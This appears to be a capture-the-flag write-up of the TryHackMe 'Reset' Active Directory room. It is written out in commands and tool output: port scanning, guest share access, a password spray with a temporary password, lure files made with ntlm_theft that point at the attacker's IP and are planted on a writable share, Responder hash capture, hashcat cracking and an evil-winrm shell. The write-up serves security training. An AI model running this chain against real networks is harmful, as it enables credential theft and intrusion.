---
description: An Insane Active Directory Box acc to Tryhackme
tags:
  - active-directory
  - constrained-delegation
  - forcepasswordchange
  - generic-all
  - generic-write
  - ntlm-coercion
  - insane
---

# Reset

{% embed url="https://tryhackme.com/room/resetui" %}

## Enumeration

### Rustscan

```
rustscan -a 10.49.189.100 -- -sCV -Pn -oA Nmap
```

```
└─$ rustscan -a 10.49.189.100 -- -sCV -Pn -oA Nmap
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Port scanning: Because every port has a story to tell.

[~] The config file is expected to be at "/home/akhilbangaru/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 10.49.189.100:53
Open 10.49.189.100:88
Open 10.49.189.100:139
Open 10.49.189.100:135
Open 10.49.189.100:389
Open 10.49.189.100:445
Open 10.49.189.100:464
Open 10.49.189.100:593
Open 10.49.189.100:636
Open 10.49.189.100:3268
Open 10.49.189.100:3269
Open 10.49.189.100:3389
Open 10.49.189.100:7680
Open 10.49.189.100:9389
Open 10.49.189.100:49670
Open 10.49.189.100:49669
Open 10.49.189.100:49673
Open 10.49.189.100:49671
Open 10.49.189.100:49676
Open 10.49.189.100:49695
Open 10.49.189.100:49701
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sCV -Pn -oA Nmap" on ip 10.49.189.100
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-30 21:41 +0530
NSE: Loaded 159 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 21:41
Completed NSE at 21:41, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 21:41
Completed NSE at 21:41, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 21:41
Completed NSE at 21:41, 0.00s elapsed
mass_dns: Using DNS server 192.168.1.254
Initiating Parallel DNS resolution of 1 host. at 21:41
mass_dns: 1/1 [#: 1, OK: 0, NX: 1, DR: 0, SF: 0, TR: 3, SY: 0]
Completed Parallel DNS resolution of 1 host. at 21:41, 4.50s elapsed
Initiating SYN Stealth Scan at 21:41
Scanning 10.49.189.100 [21 ports]
Discovered open port 445/tcp on 10.49.189.100
Discovered open port 464/tcp on 10.49.189.100
Discovered open port 135/tcp on 10.49.189.100
Discovered open port 49670/tcp on 10.49.189.100
Discovered open port 3269/tcp on 10.49.189.100
Discovered open port 139/tcp on 10.49.189.100
Discovered open port 88/tcp on 10.49.189.100
Discovered open port 389/tcp on 10.49.189.100
Discovered open port 3389/tcp on 10.49.189.100
Discovered open port 53/tcp on 10.49.189.100
Discovered open port 49695/tcp on 10.49.189.100
Discovered open port 49701/tcp on 10.49.189.100
Discovered open port 636/tcp on 10.49.189.100
Discovered open port 3268/tcp on 10.49.189.100
Discovered open port 49676/tcp on 10.49.189.100
Discovered open port 49669/tcp on 10.49.189.100
Discovered open port 9389/tcp on 10.49.189.100
Discovered open port 49673/tcp on 10.49.189.100
Discovered open port 7680/tcp on 10.49.189.100
Discovered open port 49671/tcp on 10.49.189.100
Discovered open port 593/tcp on 10.49.189.100
Completed SYN Stealth Scan at 21:41, 1.22s elapsed (21 total ports)
Initiating Service scan at 21:41
Scanning 21 services on 10.49.189.100
Completed Service scan at 21:42, 54.56s elapsed (21 services on 1 host)
NSE: Script scanning 10.49.189.100.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 21:42
Completed NSE at 21:42, 20.03s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 21:42
Completed NSE at 21:42, 3.15s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 21:42
Completed NSE at 21:42, 0.00s elapsed
Nmap scan report for 10.49.189.100
Host is up, received user-set (0.042s latency).
Scanned at 2026-12-30 21:41:18 IST for 79s

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-30 16:11:25Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: thm.corp, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped    syn-ack ttl 126
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: thm.corp, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped    syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
| ssl-cert: Subject: commonName=HayStack.thm.corp
| Issuer: commonName=HayStack.thm.corp
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-29T16:06:20
| Not valid after:  2027-06-30T16:06:20
| MD5:     3e90 8919 1d73 d319 a1e8 e7c1 eff9 6125
| SHA-1:   bce5 c32e 3f5c 4eab 04ef 176b 4f3a 9f3e 65e1 4b8e
| SHA-256: d7f8 9cad 2248 827a 535c 3f67 479e bdfb 1efa 0bcc e45b 31fd a9a6 82ca 2256 faea
| -----BEGIN CERTIFICATE-----
| MIIC5jCCAc6gAwIBAgIQUvkZqWwaCLBMLth7/jLvMTANBgkqhkiG9w0BAQsFADAc
| MRowGAYDVQQDExFIYXlTdGFjay50aG0uY29ycDAeFw0yNjEyMjkxNjA2MjBaFw0y
| NzA2MzAxNjA2MjBaMBwxGjAYBgNVBAMTEUhheVN0YWNrLnRobS5jb3JwMIIBIjAN
| BgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEApOVsezpx7548MHnR04BAY1GfX/gd
| U9z12uTFedGVMLlgwRoVdkVR3ugWdGW5ic/xn0UtGLUgxHXPJTS7gUUH+QZo7+jw
| Z/zoMo11ytvILG5HQuHSh450QNTUouog9iFBUCe6GwDsrDmDSmpH4pHMVZdeiUQI
| on0uKTB6hYSFyORcmQli8blMF4L/ktQeqlLU6VGsr3OgaqY37UOwDYEGY5nl8Myf
| giCkr1E9qP6wyU1cHw3jo3QewADrcTwlWl0XaIrDXALn9gkzleh162t2Wh3tF02z
| j2oJcDoT+iZHQ6ThdyEagsAtcefpIBdhI6GUfOzhMWU4m12Sju5mruES2QIDAQAB
| oyQwIjATBgNVHSUEDDAKBggrBgEFBQcDATALBgNVHQ8EBAMCBDAwDQYJKoZIhvcN
| AQELBQADggEBAGXaS502mVpG4Yd10IkBRfx0LmyqGb2pCZo5mXSOj4hlpuI7ppAH
| fpE6G+YzzWzZ0O4R73nlg0Eo6F0GbeUvfHi3naoNzSOEwZ4/jtcTZFmhMlHIzkri
| UPnKs3vnKfPJoR9TlidpVZ8FgYOldd+w7OxI/Tmo8GENu/f2Ine4kRAfpq7ijhgq
| bgR6c9r9bDCInNlbJF9DKFvXHwyWsnwnBp0Xdwbawn8bMyJgdveiVDYgKTukbDpy
| fOnFk05TchqGbZcbhCjGUccYhamDd4u8gEr6hAMiZo6eN4sl8ewvjrxe8n7gH2Io
| lYYHKVNuc6qe9widoFGBbMVUyOjQgIqJ+CM=
|_-----END CERTIFICATE-----
|_ssl-date: 2026-12-30T16:12:34+00:00; 0s from scanner time.
7680/tcp  open  pando-pub?    syn-ack ttl 126
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49669/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49670/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49671/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
49673/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49676/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49695/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49701/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Service Info: Host: HAYSTACK; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 25946/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 2 (port 25948/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 3 (port 2881/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|   Check 4 (port 33833/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb2-time:
|   date: 2026-12-30T16:12:18
|_  start_date: N/A
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
|_clock-skew: mean: 0s, deviation: 0s, median: 0s
```

Services : `WMI, LDAP, SMB, RDP, WINRM`

## Shares Enumeration

```
nxc smb 10.49.189.100 -u '' -p '' --shares
```

```
└─# nxc smb 10.49.189.100 -u '' -p '' --shares
SMB         10.49.189.100   445    HAYSTACK         [*] Windows 10 / Server 2019 Build 17763 x64 (name:HAYSTACK) (domain:thm.corp) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.49.189.100   445    HAYSTACK         [+] thm.corp\:
SMB         10.49.189.100   445    HAYSTACK         [-] Error enumerating shares: STATUS_ACCESS_DENIED
```

```
nxc smb 10.49.189.100 -u 'Guest' -p '' --shares
```

```
└─# nxc smb 10.49.189.100 -u 'Guest' -p '' --shares
SMB         10.49.189.100   445    HAYSTACK         [*] Windows 10 / Server 2019 Build 17763 x64 (name:HAYSTACK) (domain:thm.corp) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.49.189.100   445    HAYSTACK         [+] thm.corp\Guest:
SMB         10.49.189.100   445    HAYSTACK         [*] Enumerated shares
SMB         10.49.189.100   445    HAYSTACK         Share           Permissions     Remark
SMB         10.49.189.100   445    HAYSTACK         -----           -----------     ------
SMB         10.49.189.100   445    HAYSTACK         ADMIN$                          Remote Admin
SMB         10.49.189.100   445    HAYSTACK         C$                              Default share
SMB         10.49.189.100   445    HAYSTACK         Data            READ,WRITE
SMB         10.49.189.100   445    HAYSTACK         IPC$            READ            Remote IPC
SMB         10.49.189.100   445    HAYSTACK         NETLOGON                        Logon server share
SMB         10.49.189.100   445    HAYSTACK         SYSVOL                          Logon server share
```

* Now i downloaded everything from `SMB`

```
nxc smb 10.49.189.100 -u 'Guest' -p '' -M spider_plus -o DOWNLOAD_FLAG=True OUTPUT_FOLDER=SMB/
```

```
└─# ls
cm15qlz4.ch1.pdf  iiqsjim4.h05.pdf  wbnmjycv.gw1.txt
```

![contents of wbnmjycv.gw1.txt](<../.gitbook/assets/image (27).png>)

* wbnmjycv.gw1.txt contains a temporary password
* The password works for `Lily_Oneill`

```
nxc smb 10.49.189.100 -u users.txt -p '<REDACTED>' --continue-on-success
```

```
└─# nxc smb 10.49.189.100 -u users.txt -p '<REDACTED>' --continue-on-success
SMB         10.49.189.100   445    HAYSTACK         [*] Windows 10 / Server 2019 Build 17763 x64 (name:HAYSTACK) (domain:thm.corp) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\Administrator:ResetMe123! STATUS_ACCOUNT_RESTRICTION
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\Guest:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\krbtgt:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\HAYSTACK$:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\3091731410SA:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\ERNESTO_SILVA:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\TRACY_CARVER:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\SHAWNA_BRAY:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\CECILE_WONG:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\CYRUS_WHITEHEAD:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\DEANNE_WASHINGTON:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\ELLIOT_CHARLES:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\MICHEL_ROBINSON:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\MITCHELL_SHAW:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\FANNY_ALLISON:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\JULIANNE_HOWE:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\ROSLYN_MATHIS:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\DANIEL_CHRISTENSEN:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\MARCELINO_BALLARD:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\CRUZ_HALL:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\HOWARD_PAGE:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\STEWART_SANTANA:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\LINDSAY_SCHULTZ:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\TABATHA_BRITT:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\RICO_PEARSON:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\DARLA_WINTERS:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\ANDY_BLACKWELL:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [+] thm.corp\LILY_ONEILL:ResetMe123! (Guest)
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\CHERYL_MULLINS:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\LETHA_MAYO:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\HORACE_BOYLE:ResetMe123! STATUS_ACCOUNT_RESTRICTION
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\CHRISTINA_MCCORMICK:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\3811465497SA:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\MORGAN_SELLERS:ResetMe123! STATUS_ACCOUNT_RESTRICTION
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\MARION_CLAY:ResetMe123! STATUS_ACCOUNT_RESTRICTION
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\3966486072SA:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\TED_JACOBSON:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\AUGUSTA_HAMILTON:ResetMe123! STATUS_ACCOUNT_RESTRICTION
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\TREVOR_MELTON:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\LEANN_LONG:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\RAQUEL_BENSON:ResetMe123! STATUS_LOGON_FAILURE
SMB         10.49.189.100   445    HAYSTACK         [-] thm.corp\AUTOMATE:ResetMe123! STATUS_LOGON_FAILURE
```

## Access as automate

* Since we found we have `write` permission over the share `Data` we could try `NTLM Coercion`

```
ntlm_theft --server 192.168.165.77 -f '@' -g all
```

```
└─# ntlm_theft --server 192.168.165.77 -f '@' -g all
Created: @/@.scf (BROWSE TO FOLDER)
Created: @/@-(url).url (BROWSE TO FOLDER)
Created: @/@-(icon).url (BROWSE TO FOLDER)
Created: @/@.lnk (BROWSE TO FOLDER)
Created: @/@.rtf (OPEN)
Created: @/@-(stylesheet).xml (OPEN)
Created: @/@-(fulldocx).xml (OPEN)
Created: @/@.htm (OPEN FROM DESKTOP WITH CHROME, IE OR EDGE)
Created: @/@-(handler).htm (OPEN FROM DESKTOP WITH CHROME, IE OR EDGE)
Created: @/@-(includepicture).docx (OPEN)
Created: @/@-(remotetemplate).docx (OPEN)
Created: @/@-(frameset).docx (OPEN)
Created: @/@-(externalcell).xlsx (OPEN)
Created: @/@.wax (OPEN)
Created: @/@.m3u (OPEN IN WINDOWS MEDIA PLAYER ONLY)
Created: @/@.asx (OPEN)
Created: @/@.jnlp (OPEN)
Created: @/@.application (DOWNLOAD AND OPEN)
Created: @/@.pdf (OPEN AND ALLOW)
Created: @/zoom-attack-instructions.txt (PASTE TO CHAT)
Created: @/@.library-ms (BROWSE TO FOLDER)
Created: @/Autorun.inf (BROWSE TO FOLDER)
Created: @/desktop.ini (BROWSE TO FOLDER)
Created: @/@.theme (THEME TO INSTALL)
Created: @/@.bat (BROWSE TO FOLDER)
Generation Complete.
```

### NTLM Coercion

```
smbclient //10.49.189.100/Data -U 'Guest%'
```

```
└─# smbclient //10.49.189.100/Data -U 'Guest%'
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Wed Jul 19 14:10:57 2023
  ..                                  D        0  Wed Jul 19 14:10:57 2023
  onboarding                          D        0  Sat Jan 27 02:53:22 2024

		7863807 blocks of size 4096. 3007062 blocks available
smb: \> prompt off
smb: \> recurse on
smb: \> mput *
putting file Autorun.inf as \Autorun.inf (0.6 kB/s) (average 0.6 kB/s)
putting file @-(frameset).docx as \@-(frameset).docx (76.2 kB/s) (average 37.7 kB/s)
putting file @.lnk as \@.lnk (16.0 kB/s) (average 30.5 kB/s)
putting file @.bat as \@.bat (0.3 kB/s) (average 23.2 kB/s)
putting file @-(stylesheet).xml as \@-(stylesheet).xml (1.2 kB/s) (average 18.9 kB/s)
putting file @.application as \@.application (11.4 kB/s) (average 17.6 kB/s)
putting file @-(handler).htm as \@-(handler).htm (0.2 kB/s) (average 10.2 kB/s)
putting file @.odt as \@.odt (47.7 kB/s) (average 13.5 kB/s)
putting file @-(remotetemplate).docx as \@-(remotetemplate).docx (155.6 kB/s) (average 27.5 kB/s)
putting file @-(externalcell).xlsx as \@-(externalcell).xlsx (44.7 kB/s) (average 28.8 kB/s)
putting file @.pdf as \@.pdf (5.7 kB/s) (average 27.2 kB/s)
putting file @.wax as \@.wax (0.5 kB/s) (average 25.5 kB/s)
putting file @-(url).url as \@-(url).url (0.5 kB/s) (average 24.1 kB/s)
putting file @.scf as \@.scf (0.7 kB/s) (average 22.8 kB/s)
putting file @-(includepicture).docx as \@-(includepicture).docx (76.8 kB/s) (average 25.6 kB/s)
putting file @.asx as \@.asx (1.1 kB/s) (average 24.4 kB/s)
putting file @-(icon).url as \@-(icon).url (0.9 kB/s) (average 23.3 kB/s)
putting file @.m3u as \@.m3u (0.4 kB/s) (average 22.3 kB/s)
putting file desktop.ini as \desktop.ini (0.4 kB/s) (average 21.3 kB/s)
putting file @-(fulldocx).xml as \@-(fulldocx).xml (402.8 kB/s) (average 42.7 kB/s)
putting file @.htm as \@.htm (0.6 kB/s) (average 41.0 kB/s)
putting file zoom-attack-instructions.txt as \zoom-attack-instructions.txt (0.9 kB/s) (average 39.5 kB/s)
putting file @.library-ms as \@.library-ms (9.3 kB/s) (average 38.4 kB/s)
putting file @.theme as \@.theme (13.2 kB/s) (average 37.5 kB/s)
putting file @.rtf as \@.rtf (0.2 kB/s) (average 33.2 kB/s)
putting file @.jnlp as \@.jnlp (1.5 kB/s) (average 32.3 kB/s)
smb: \> cd onboarding\
smb: \onboarding\> mput *
putting file Autorun.inf as \onboarding\Autorun.inf (0.4 kB/s) (average 30.7 kB/s)
putting file @-(frameset).docx as \onboarding\@-(frameset).docx (78.0 kB/s) (average 32.0 kB/s)
putting file @.lnk as \onboarding\@.lnk (17.9 kB/s) (average 31.7 kB/s)
putting file @.bat as \onboarding\@.bat (0.4 kB/s) (average 30.9 kB/s)
putting file @-(stylesheet).xml as \onboarding\@-(stylesheet).xml (1.4 kB/s) (average 30.2 kB/s)
putting file @.application as \onboarding\@.application (12.4 kB/s) (average 29.8 kB/s)
putting file @-(handler).htm as \onboarding\@-(handler).htm (1.0 kB/s) (average 29.1 kB/s)
putting file @.odt as \onboarding\@.odt (53.3 kB/s) (average 29.7 kB/s)
putting file @-(remotetemplate).docx as \onboarding\@-(remotetemplate).docx (152.8 kB/s) (average 33.4 kB/s)
putting file @-(externalcell).xlsx as \onboarding\@-(externalcell).xlsx (48.1 kB/s) (average 33.7 kB/s)
putting file @.pdf as \onboarding\@.pdf (6.3 kB/s) (average 33.2 kB/s)
putting file @.wax as \onboarding\@.wax (0.5 kB/s) (average 32.5 kB/s)
putting file @-(url).url as \onboarding\@-(url).url (0.5 kB/s) (average 31.9 kB/s)
putting file @.scf as \onboarding\@.scf (0.7 kB/s) (average 31.2 kB/s)
putting file @-(includepicture).docx as \onboarding\@-(includepicture).docx (49.4 kB/s) (average 31.8 kB/s)
putting file @.asx as \onboarding\@.asx (1.2 kB/s) (average 31.2 kB/s)
putting file @-(icon).url as \onboarding\@-(icon).url (0.9 kB/s) (average 30.7 kB/s)
putting file @.m3u as \onboarding\@.m3u (0.4 kB/s) (average 30.1 kB/s)
putting file desktop.ini as \onboarding\desktop.ini (0.4 kB/s) (average 29.6 kB/s)
putting file @-(fulldocx).xml as \onboarding\@-(fulldocx).xml (409.7 kB/s) (average 39.1 kB/s)
putting file @.htm as \onboarding\@.htm (0.7 kB/s) (average 38.4 kB/s)
putting file zoom-attack-instructions.txt as \onboarding\zoom-attack-instructions.txt (1.0 kB/s) (average 37.8 kB/s)
putting file @.library-ms as \onboarding\@.library-ms (9.9 kB/s) (average 37.4 kB/s)
putting file @.theme as \onboarding\@.theme (14.2 kB/s) (average 37.0 kB/s)
putting file @.rtf as \onboarding\@.rtf (0.9 kB/s) (average 36.4 kB/s)
putting file @.jnlp as \onboarding\@.jnlp (1.6 kB/s) (average 35.9 kB/s)
smb: \onboarding\> exit
```

```
responder -I tun0 -dPv
```

![Responder capturing hash](<../.gitbook/assets/image 1 (16).png>)

```
hashcat -m 5600 ntlm_2.hash /usr/share/wordlists/rockyou.txt -O
```

```
└─# hashcat -m 5600 ntlm_2.hash /usr/share/wordlists/rockyou.txt -O
hashcat (v8.1.0) starting

nvmlDeviceGetFanSpeed(): Not Supported

CUDA API (CUDA 13.2)
====================
* Device #01: NVIDIA GeForce RTX 5060 Laptop GPU, 6464/7702 MB, 26MCU

OpenCL API (OpenCL 3.0 CUDA 13.2.88)
====================================
- Platform #01: NVIDIA CUDA [NVIDIA Corporation]
  * Device #02: NVIDIA GeForce RTX 5060 Laptop GPU, skipped

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG)
===================================================================================================================
- Platform #02: Portable Computing Language [The pocl project]
  * Device #03: cpu-skylake-avx512-AMD Ryzen 9 8940HX with Radeon Graphics, skipped

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 27
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 51

INFO: All hashes found as potfile and/or empty entries! Use --show to display them.
      For more information, see https://hashcat.net/faq/potfile

Started: Wed Dec 30 23:30:25 2026
Stopped: Wed Dec 30 23:30:26 2026
```

* Since i already cracked it so we can use `--show` to show the cracked `pasword`

```
 hashcat -m 5600 ntlm_2.hash /usr/share/wordlists/rockyou.txt --show
```

![cracked hash in hashcat potfile](<../.gitbook/assets/image 2 (15).png>)

### User.txt

{% embed url="https://github.com/NTHSec/nxcspray" %}

* I ran `nxcspray` with the creds of `automate`

```
└─# nxcspray winrm,smb,rdp 10.49.189.100 -u automate -p <REDACTED>
[+] Spraying protocol: winrm
    -> Target: 10.49.189.100
WINRM       10.49.189.100   5985   HAYSTACK         [*] Windows 10 / Server 2019 Build 17763 (name:HAYSTACK) (domain:thm.corp)
WINRM       10.49.189.100   5985   HAYSTACK         [+] thm.corp\automate:<REDACTED> (Pwn3d!)
[+] Spraying protocol: smb
    -> Target: 10.49.189.100
SMB         10.49.189.100   445    HAYSTACK         [*] Windows 10 / Server 2019 Build 17763 x64 (name:HAYSTACK) (domain:thm.corp) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.49.189.100   445    HAYSTACK         [+] thm.corp\automate:<REDACTED>
[+] Spraying protocol: rdp
    -> Target: 10.49.189.100
RDP         10.49.189.100   3389   HAYSTACK         [*] Windows 10 or Windows Server 2016 Build 17763 (name:HAYSTACK) (domain:thm.corp) (nla:True)
RDP         10.49.189.100   3389   HAYSTACK         [+] thm.corp\automate:<REDACTED>
```

* We can authenticate with `winrm`

```
evil-winrm -i 10.49.189.100 -u automate -p <REDACTED>
```

```
└─# evil-winrm -i 10.49.189.100 -u automate -p <REDACTED>

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\automate\Documents> type ../Desktop/user.txt
<REDACTED>
*Evil-WinRM* PS C:\Users\automate\Documents> exit
```

## Username Enumeration

```
nxc smb 10.49.189.100 -u '' -p '' --users
```

```
└─# nxc smb 10.49.189.100 -u '' -p '' --users
SMB         10.49.189.100   445    HAYSTACK         [*] Windows 10 / Server 2019 Build 17763 x64 (name:HAYSTACK) (domain:thm.corp) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.49.189.100   445    HAYSTACK         [+] thm.corp\:
```

```
nxc smb 10.49.189.100 -u 'Guest' -p '' --users
```

```
└─# nxc smb 10.49.189.100 -u 'Guest' -p '' --users
SMB         10.49.189.100   445    HAYSTACK         [*] Windows 10 / Server 2019 Build 17763 x64 (name:HAYSTACK) (domain:thm.corp) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.49.189.100   445    HAYSTACK         [+] thm.corp\Guest:
```

```
nxc smb 10.49.189.100 -u 'Guest' -p '' --rid 20000
```

```
└─# nxc smb 10.49.189.100 -u 'Guest' -p '' --rid 20000
SMB         10.49.189.100   445    HAYSTACK         [*] Windows 10 / Server 2019 Build 17763 x64 (name:HAYSTACK) (domain:thm.corp) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.49.189.100   445    HAYSTACK         [+] thm.corp\Guest:
SMB         10.49.189.100   445    HAYSTACK         498: THM\Enterprise Read-only Domain Controllers (SidTypeGroup)
SMB         10.49.189.100   445    HAYSTACK         500: THM\Administrator (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         501: THM\Guest (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         502: THM\krbtgt (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         512: THM\Domain Admins (SidTypeGroup)
SMB         10.49.189.100   445    HAYSTACK         513: THM\Domain Users (SidTypeGroup)
SMB         10.49.189.100   445    HAYSTACK         514: THM\Domain Guests (SidTypeGroup)
SMB         10.49.189.100   445    HAYSTACK         515: THM\Domain Computers (SidTypeGroup)
SMB         10.49.189.100   445    HAYSTACK         516: THM\Domain Controllers (SidTypeGroup)
SMB         10.49.189.100   445    HAYSTACK         517: THM\Cert Publishers (SidTypeAlias)
SMB         10.49.189.100   445    HAYSTACK         518: THM\Schema Admins (SidTypeGroup)
SMB         10.49.189.100   445    HAYSTACK         519: THM\Enterprise Admins (SidTypeGroup)
SMB         10.49.189.100   445    HAYSTACK         520: THM\Group Policy Creator Owners (SidTypeGroup)
SMB         10.49.189.100   445    HAYSTACK         521: THM\Read-only Domain Controllers (SidTypeGroup)
SMB         10.49.189.100   445    HAYSTACK         522: THM\Cloneable Domain Controllers (SidTypeGroup)
SMB         10.49.189.100   445    HAYSTACK         525: THM\Protected Users (SidTypeGroup)
SMB         10.49.189.100   445    HAYSTACK         526: THM\Key Admins (SidTypeGroup)
SMB         10.49.189.100   445    HAYSTACK         527: THM\Enterprise Key Admins (SidTypeGroup)
